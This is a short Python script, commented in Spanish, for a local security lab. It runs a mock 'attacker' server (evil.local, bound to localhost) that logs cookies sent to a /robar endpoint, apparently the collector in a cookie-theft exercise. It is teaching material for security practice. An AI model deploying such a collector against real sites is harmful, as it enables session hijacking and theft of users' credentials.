#!/usr/bin/env python3
"""Servidor del "atacante" del lab (evil.local). Registra lo que le llega a /robar.
Solo para tu laboratorio local."""
import datetime, os
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

RUN = os.environ.get("LAB_RUN", os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", ".run"))
os.makedirs(RUN, exist_ok=True)
LOG = os.path.join(RUN, "robado.log")

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/robar":
            c = parse_qs(u.query, keep_blank_values=True).get("c", [""])[0]
            line = f"{datetime.datetime.now():%H:%M:%S} cookie recibida: '{c}'"
            open(LOG, "a").write(line + "\n")
        self.send_response(204)
        self.end_headers()

    def log_message(self, *a):
        pass

if __name__ == "__main__":
    ThreadingHTTPServer(("127.0.0.1", 9000), H).serve_forever()
